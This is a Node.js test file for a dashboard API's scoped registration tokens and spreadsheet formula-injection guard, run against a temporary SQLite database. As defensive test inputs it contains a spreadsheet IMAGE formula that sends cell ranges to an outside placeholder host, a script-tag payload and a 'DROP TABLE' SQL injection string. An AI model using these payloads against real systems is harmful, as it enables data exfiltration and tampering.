'use strict';
// Token de REGISTRO com escopo (Michele/Bsan Home, 02/12/2026) + fórmula injetada no espelho das planilhas.
// Servidor real numa base SQLite TEMPORÁRIA. Nada de produção é lido ou gravado.
const test = require('node:test'), assert = require('node:assert/strict'), fs = require('node:fs'), os = require('node:os'), path = require('node:path'),
  net = require('node:net'), { spawn } = require('node:child_process'), { once } = require('node:events'), { DatabaseSync } = require('node:sqlite');
const root = path.resolve(__dirname, '..');

test('fórmula injetada: texto que começa com = + - @ vai p/ a planilha como texto', () => {
  const { semFormula } = require('../espelho-planilhas');
  assert.equal(semFormula('=IMAGE("https://fora/?"&A2:A50)'), '\'=IMAGE("https://fora/?"&A2:A50)');
  for (const s of ['+1+1', '-2+3', '@SUM(A1)', '  =HYPERLINK("x")', '\t=1']) assert.equal(semFormula(s), "'" + s, s);
  for (const s of ['Feita em 02/12/2026. Subi o preço', 'Ação registrada', '', 'R$ -5']) assert.equal(semFormula(s), s, s);
  assert.equal(semFormula(-5), -5); assert.equal(semFormula(12.5), 12.5); assert.equal(semFormula(null), null);
});

test('token de registro: só registra, só na empresa do escopo, nada mais', { timeout: 90000 }, async t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bsan-registro-')), file = path.join(dir, 'painel.db'), raw = new DatabaseSync(file);
  raw.exec(`CREATE TABLE usuarios(id INTEGER PRIMARY KEY,nome TEXT,email TEXT UNIQUE,senha TEXT,perfil TEXT,gestor_ref TEXT,ativo INTEGER);
    CREATE TABLE operacoes(empresa TEXT,marketplace TEXT,gestor TEXT,meta_margem REAL);
    CREATE TABLE datasets(nome TEXT PRIMARY KEY,json TEXT,atualizado TEXT);
    CREATE TABLE vendas(id TEXT PRIMARY KEY,data TEXT,empresa TEXT,canal TEXT,status TEXT);
    CREATE TABLE demandas(id TEXT PRIMARY KEY,competencia TEXT,empresa TEXT,canal TEXT,ponto TEXT,gestor TEXT,sku TEXT,anuncio_id TEXT,titulo TEXT,tipo TEXT,causa TEXT,mc_pct REAL,meta REAL,fat REAL,risco REAL,qtd REAL,pedidos INTEGER,estado TEXT,criado_em TEXT,prazo_dias INTEGER);
    CREATE TABLE tratativas(id INTEGER PRIMARY KEY,demanda_id TEXT,gestor TEXT,acao TEXT,causa TEXT,obs TEXT,estado TEXT,registrado_em TEXT,reacao_h REAL,origem TEXT);
    CREATE TABLE resultados(id INTEGER PRIMARY KEY,demanda_id TEXT,verificado_em TEXT,mc_antes REAL,mc_depois REAL,desfecho TEXT,recuperado REAL);`);
  const { hashSenha } = require('../auth'), hash = hashSenha('Registro-local-2026');
  raw.prepare('INSERT INTO usuarios VALUES(1,?,?,?,?,NULL,1)').run('Michele – Direção', 'michele@qa.local', hash, 'direcao');
  raw.prepare('INSERT INTO usuarios VALUES(2,?,?,?,?,NULL,1)').run('Direção QA', 'direcao@qa.local', hash, 'direcao');
  for (const [e, g] of [['Bsan Home', 'Michele'], ['Bsan Shop', 'Bruno'], ['Powerfull Imports', 'Marcos']]) raw.prepare('INSERT INTO operacoes VALUES(?,?,?,?)').run(e, 'Mercado Livre', g, 15);
  for (const [e, g] of [['Bsan Shop', 'Weskley'], ['Powerfull Imports', 'Larissa']]) raw.prepare('INSERT INTO operacoes VALUES(?,?,?,?)').run(e, 'TikTok Shop', g, 15);
  const criado = new Date(Date.now() - 3 * 864e5).toISOString(), diaCriado = criado.slice(0, 10);
  const dem = raw.prepare('INSERT INTO demandas(id,competencia,empresa,canal,gestor,sku,titulo,tipo,estado,criado_em,prazo_dias) VALUES(?,?,?,?,?,?,?,?,?,?,?)');
  dem.run('home-1', '2026-12', 'Bsan Home', 'Mercado Livre', 'Michele', 'SKU-H1', 'Produto Home', 'Correção de Margem', 'diag', criado, 2);
  dem.run('home-2', '2026-12', 'Bsan Home', 'Mercado Livre', 'Michele', 'SKU-H2', 'Produto Home 2', 'Correção de Margem', 'diag', criado, 2);
  dem.run('shop-1', '2026-12', 'Bsan Shop', 'Mercado Livre', 'Bruno', 'SKU-S1', 'Produto Shop', 'Correção de Margem', 'diag', criado, 2);
  dem.run('tt-shop', '2026-12', 'Bsan Shop', 'TikTok Shop', 'Weskley', 'SKU-T1', 'Produto TikTok Bsan', 'Correção de Margem', 'diag', criado, 2);
  dem.run('tt-pw', '2026-12', 'Powerfull Imports', 'TikTok Shop', 'Larissa', 'SKU-T2', 'Produto TikTok PW', 'Correção de Margem', 'diag', criado, 2);
  dem.run('pw-ml', '2026-12', 'Powerfull Imports', 'Mercado Livre', 'Marcos', 'SKU-P1', 'Produto PW ML', 'Correção de Margem', 'diag', criado, 2);
  dem.run('tt-home', '2026-12', 'Bsan Home', 'TikTok Shop', 'Michele', 'SKU-T3', 'TikTok de empresa fora da lista', 'Correção de Margem', 'diag', criado, 2);
  raw.close();

  process.env.BSAN_DB = 'sqlite'; process.env.SQLITE_FILE = file; delete process.env.DATABASE_URL;
  const dbx = require('../dbx'), { criarServicoTokens, ROTA_REGISTRO } = require('../servico-tokens'), ts = criarServicoTokens(dbx);

  await t.test('criação: empresa precisa existir com o nome exato e o prazo é de no máximo 30 dias', async () => {
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'bsan home', dias: 30 }), /empresa não cadastrada/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan', dias: 30 }), /empresa não cadastrada/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan Home', dias: 31 }), /entre 1 e 30/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan Home', dias: 0 }), /entre 1 e 30/);
  });
  const reg = await ts.criar({ email: 'michele@qa.local', nome: 'Michele registro', dias: 30, registrar: 'Bsan Home' });
  const leit = await ts.criar({ email: 'michele@qa.local', nome: 'Michele leitura', dias: 30 });
  assert.deepEqual(reg.escopo, { acao: 'registrar', empresas: ['Bsan Home'], canal: null, empresa: 'Bsan Home' });
  assert.equal(JSON.parse((await dbx.get('SELECT escopo FROM tokens_servico WHERE id=?', [reg.id])).escopo).empresa, 'Bsan Home', 'token de 1 empresa sem canal segue gravado no formato antigo');

  // (16/12/2026) Otto: várias empresas e SÓ um canal
  await t.test('criação por canal: cada empresa precisa ter aquela operação; canal sem empresa é recusado', async () => {
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan Shop,Bsan Home', canal: 'TikTok Shop', dias: 30 }), /Bsan Home não tem a operação TikTok Shop/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan Shop', canal: 'tiktok shop', dias: 30 }), /não tem a operação/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan Shop,Bsan', canal: 'TikTok Shop', dias: 30 }), /empresa não cadastrada/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', canal: 'TikTok Shop', dias: 30 }), /só vale junto/);
    await assert.rejects(ts.criar({ email: 'michele@qa.local', registrar: 'Bsan Shop', canal: '  ', dias: 30 }), /canal vazio/);
  });
  const tt = await ts.criar({ email: 'michele@qa.local', nome: 'Otto TikTok', dias: 30, registrar: 'Bsan Shop, Powerfull Imports', canal: 'TikTok Shop' });
  assert.deepEqual(tt.escopo.empresas, ['Bsan Shop', 'Powerfull Imports']); assert.equal(tt.escopo.canal, 'TikTok Shop');
  assert.equal(leit.escopo, null);

  const reservation = net.createServer().listen(0, '127.0.0.1'); await once(reservation, 'listening'); const port = reservation.address().port; await new Promise(r => reservation.close(r));
  const env = { ...process.env, PORT: String(port), AUTH_REQUIRED: '1', BSAN_DB: 'sqlite', SQLITE_FILE: file, JWT_SECRET: 'qa-registro-segredo-somente-local-2026', BC_QA_NO_WORKER: '1' };
  delete env.DATABASE_URL; delete env.PRODUTOS_DATABASE_URL; delete env.PLANILHAS_URL; delete env.PLANILHAS_TOKEN;
  const child = spawn(process.execPath, ['api.js'], { cwd: root, env, windowsHide: true, stdio: ['ignore', 'pipe', 'pipe'] }); let out = '';
  child.stdout.on('data', d => out += d); child.stderr.on('data', d => out += d);
  t.after(async () => { if (child.exitCode === null) { child.kill(); await once(child, 'exit'); } });
  await new Promise((resolve, reject) => { const to = setTimeout(() => reject(Error('API não iniciou: ' + out.slice(-800))), 15000);
    const ck = () => { if (out.includes('BsanControl 2.0 API')) { clearTimeout(to); resolve(); } else setTimeout(ck, 100); }; ck(); });
  const base = 'http://127.0.0.1:' + port;
  const req = async (url, token, method = 'GET', body) => { const r = await fetch(base + url, { method, headers: { ...(token ? { Authorization: 'Bearer ' + token } : {}), ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}) }, body: body !== undefined ? (typeof body === 'string' ? body : JSON.stringify(body)) : undefined });
    let data = null; try { data = await r.json(); } catch (e) { } return { status: r.status, data }; };
  const hoje = new Date(Date.now() - 3 * 36e5).toISOString().slice(0, 10);
  const contar = async () => +(await dbx.get('SELECT COUNT(*) n FROM tratativas')).n;
  const texto = 'Revisei o preço do anúncio e subi a promoção para segurar a margem.';

  await t.test('registra na demanda da Bsan Home: acrescenta, carimba o servidor e marca a demanda', async () => {
    const r = await req(ROTA_REGISTRO, reg.token, 'POST', { demanda_id: 'home-1', data: hoje, texto });
    assert.equal(r.status, 200, JSON.stringify(r.data)); assert.equal(r.data.ok, true); assert.equal(r.data.feito_em, hoje);
    const row = await dbx.get('SELECT * FROM tratativas WHERE demanda_id=?', ['home-1']);
    assert.equal(row.acao, 'Ação registrada'); assert.equal(row.gestor, 'Michele'); assert.equal(row.feito_em, hoje); assert.equal(row.via_token, reg.id);
    assert.equal(row.origem, null, 'origem vazia — o db-sync apaga qualquer outra');
    assert.ok(row.obs.startsWith('Feita em ' + hoje.slice(8, 10) + '/' + hoje.slice(5, 7) + '/' + hoje.slice(0, 4) + '. ' + texto));
    assert.ok(Math.abs(Date.parse(row.registrado_em) - Date.now()) < 60e3, 'hora do servidor');
    assert.equal((await dbx.get('SELECT estado FROM demandas WHERE id=?', ['home-1'])).estado, 'trat');
  });
  await t.test('demanda de outra empresa (Bsan Shop, nome parecido) é recusada e nada é gravado', async () => {
    const antes = await contar();
    const r = await req(ROTA_REGISTRO, reg.token, 'POST', { demanda_id: 'shop-1', data: hoje, texto }); assert.equal(r.status, 403, JSON.stringify(r.data));
    assert.equal(await contar(), antes); assert.equal((await dbx.get('SELECT estado FROM demandas WHERE id=?', ['shop-1'])).estado, 'diag');
  });
  await t.test('validação: data futura, anterior à demanda, formato errado, texto curto ou não-texto, demanda inexistente', async () => {
    const antes = await contar(), amanha = new Date(Date.parse(hoje + 'T12:00:00Z') + 864e5).toISOString().slice(0, 10);
    const antesDaDemanda = new Date(Date.parse(diaCriado + 'T12:00:00Z') - 864e5).toISOString().slice(0, 10);
    for (const [body, st] of [[{ demanda_id: 'home-2', data: amanha, texto }, 400], [{ demanda_id: 'home-2', data: antesDaDemanda, texto }, 400],
      [{ demanda_id: 'home-2', data: '02/12/2026', texto }, 400], [{ demanda_id: 'home-2', data: '2026-02-30', texto }, 400],
      [{ demanda_id: 'home-2', data: hoje, texto: 'curto' }, 400], [{ demanda_id: 'home-2', data: hoje, texto: { a: 1 } }, 400],
      [{ demanda_id: 'home-2', data: hoje, texto: 'x'.repeat(4001) }, 400], [{ demanda_id: ['home-2'], data: hoje, texto }, 400],
      [{ demanda_id: 'nao-existe', data: hoje, texto }, 404], ['nao é json', 400], [[1, 2], 400]]) {
      const r = await req(ROTA_REGISTRO, reg.token, 'POST', body); assert.equal(r.status, st, JSON.stringify(body).slice(0, 80) + ' → ' + JSON.stringify(r.data)); }
    assert.equal(await contar(), antes);
  });
  await t.test('texto com cara de fórmula ou HTML é gravado como texto, sem mexer em nada', async () => {
    const malicioso = '=IMAGE("https://fora/?"&A2:A50) <script>alert(1)</script> \'; DROP TABLE tratativas; --';
    const r = await req(ROTA_REGISTRO, reg.token, 'POST', { demanda_id: 'home-2', data: hoje, texto: malicioso }); assert.equal(r.status, 200, JSON.stringify(r.data));
    const row = await dbx.get('SELECT obs FROM tratativas WHERE demanda_id=? ORDER BY id DESC', ['home-2']); assert.ok(row.obs.endsWith(malicioso));
    assert.ok(await contar() >= 2, 'a tabela segue lá');
  });
  await t.test('o token de registro não lê nada nem alcança outra rota', async () => {
    for (const [url, m, b] of [['/api/leitura', 'GET'], ['/api/leitura/status', 'GET'], ['/api/demandas', 'GET'], ['/api/dataset', 'GET'], ['/api/extras', 'GET'],
      ['/api/sessao', 'GET'], [ROTA_REGISTRO, 'GET'], ['/api/admin/usuarios', 'GET'], ['/api/gestao/fechamento', 'GET'],
      ['/api/tratativas', 'POST', { demanda_id: 'home-2', acao: 'x', obs: 'texto bem comprido aqui' }], ['/api/comandos', 'POST', { tipo: 'reaplicar_promo', demanda_id: 'home-2' }],
      ['/api/envios', 'POST', { rows: [] }], ['/api/admin/usuarios', 'POST', { nome: 'x' }], ['/api/trocar-senha', 'POST', {}], ['/api/servico/registrar-acao/', 'POST', {}],
      [ROTA_REGISTRO + 'x', 'POST', {}], ['/api/cache/clear', 'POST', {}]]) {
      const r = await req(url, reg.token, m, b); assert.ok([401, 403].includes(r.status), m + ' ' + url + ' → ' + r.status + ' ' + JSON.stringify(r.data)); }
  });
  await t.test('o token de LEITURA continua lendo e não alcança a rota de registro', async () => {
    assert.equal((await req('/api/leitura', leit.token)).status, 200);
    const antes = await contar(), r = await req(ROTA_REGISTRO, leit.token, 'POST', { demanda_id: 'home-2', data: hoje, texto }); assert.equal(r.status, 403, JSON.stringify(r.data));
    assert.equal(await contar(), antes);
  });
  await t.test('login comum (mesmo da Direção) não usa a rota de registro', async () => {
    const l = await req('/api/login', null, 'POST', { email: 'direcao@qa.local', senha: 'Registro-local-2026' }); assert.equal(l.status, 200, JSON.stringify(l.data));
    const antes = await contar(), r = await req(ROTA_REGISTRO, l.data.token, 'POST', { demanda_id: 'home-2', data: hoje, texto }); assert.equal(r.status, 403, JSON.stringify(r.data));
    assert.equal(await contar(), antes);
  });
  await t.test('token por canal: registra no TikTok das duas empresas e em nada mais', async () => {
    for (const id of ['tt-shop', 'tt-pw']) {
      const r = await req(ROTA_REGISTRO, tt.token, 'POST', { demanda_id: id, data: hoje, texto }); assert.equal(r.status, 200, id + ' ' + JSON.stringify(r.data));
      assert.equal(r.data.canal, 'TikTok Shop');
      const row = await dbx.get('SELECT * FROM tratativas WHERE demanda_id=? ORDER BY id DESC', [id]); assert.equal(row.via_token, tt.id); assert.equal(row.origem, null);
    }
    assert.equal((await dbx.get('SELECT gestor FROM tratativas WHERE demanda_id=? ORDER BY id DESC', ['tt-pw'])).gestor, 'Larissa', 'gestor da demanda, não o dono do token');
    const antes = await contar();
    for (const id of ['shop-1', 'pw-ml', 'tt-home', 'home-2']) {   // mesma empresa outro canal · mesmo canal outra empresa · empresa de outro token
      const r = await req(ROTA_REGISTRO, tt.token, 'POST', { demanda_id: id, data: hoje, texto }); assert.equal(r.status, 403, id + ' → ' + JSON.stringify(r.data)); }
    assert.equal(await contar(), antes);
    for (const id of ['shop-1', 'pw-ml', 'tt-home']) assert.equal((await dbx.get('SELECT estado FROM demandas WHERE id=?', [id])).estado, 'diag', id);
    for (const [url, m] of [['/api/leitura', 'GET'], ['/api/demandas', 'GET'], ['/api/tratativas', 'POST']])
      assert.ok([401, 403].includes((await req(url, tt.token, m, m === 'POST' ? { demanda_id: 'tt-shop', acao: 'x', obs: 'texto bem comprido aqui' } : undefined)).status), url);
  });
  await t.test('o token antigo (1 empresa) não ganhou o TikTok de outra empresa', async () => {
    const antes = await contar(), r = await req(ROTA_REGISTRO, reg.token, 'POST', { demanda_id: 'tt-shop', data: hoje, texto }); assert.equal(r.status, 403, JSON.stringify(r.data));
    assert.equal(await contar(), antes);
  });
  await t.test('limite de 100 registros por dia por token', async () => {
    const agora = new Date().toISOString();
    for (let i = 0; i < 100; i++) await dbx.run('INSERT INTO tratativas(demanda_id,gestor,acao,obs,estado,registrado_em,via_token) VALUES(?,?,?,?,?,?,?)', ['home-2', 'Michele', 'Ação registrada', 'carga do teste', 'trat', agora, reg.id]);
    const r = await req(ROTA_REGISTRO, reg.token, 'POST', { demanda_id: 'home-2', data: hoje, texto }); assert.equal(r.status, 429, JSON.stringify(r.data));
  });
  await t.test('escopo corrompido no banco: o token é recusado inteiro (não vira token de leitura)', async () => {
    const outro = await ts.criar({ email: 'michele@qa.local', nome: 'corrompido', dias: 10, registrar: 'Bsan Home' });
    for (const v of ['{lixo', '{"acao":"ler","empresa":"Bsan Home"}', '{"acao":"registrar"}', '{"acao":"registrar","empresa":""}',
      '{"acao":"registrar","empresas":[]}', '{"acao":"registrar","empresas":"Bsan Home"}', '{"acao":"registrar","empresas":["Bsan Home",""]}',
      '{"acao":"registrar","empresas":["Bsan Home"],"canal":""}', '{"acao":"registrar","empresas":["Bsan Home"],"canal":5}',
      '{"acao":"registrar","empresa":"Bsan Home","empresas":["Bsan Shop"]}', '{"acao":"registrar","empresas":[" Bsan Home"]}', '[]', 'null']) {
      await dbx.run('UPDATE tokens_servico SET escopo=? WHERE id=?', [v, outro.id]);
      assert.equal((await req('/api/leitura', outro.token)).status, 401, v);
      assert.equal((await req(ROTA_REGISTRO, outro.token, 'POST', { demanda_id: 'home-2', data: hoje, texto })).status, 401, v);
    }
  });
  await t.test('cada uso fica registrado, inclusive os recusados', async () => {
    const u = await ts.usos(reg.id, 200); assert.ok(u.some(x => +x.permitido === 1)); assert.ok(u.some(x => +x.permitido === 0));
  });
  await t.test('revogado para na hora', async () => {
    await ts.revogar(reg.id, 'teste');
    assert.equal((await req(ROTA_REGISTRO, reg.token, 'POST', { demanda_id: 'home-2', data: hoje, texto })).status, 401);
  });
});
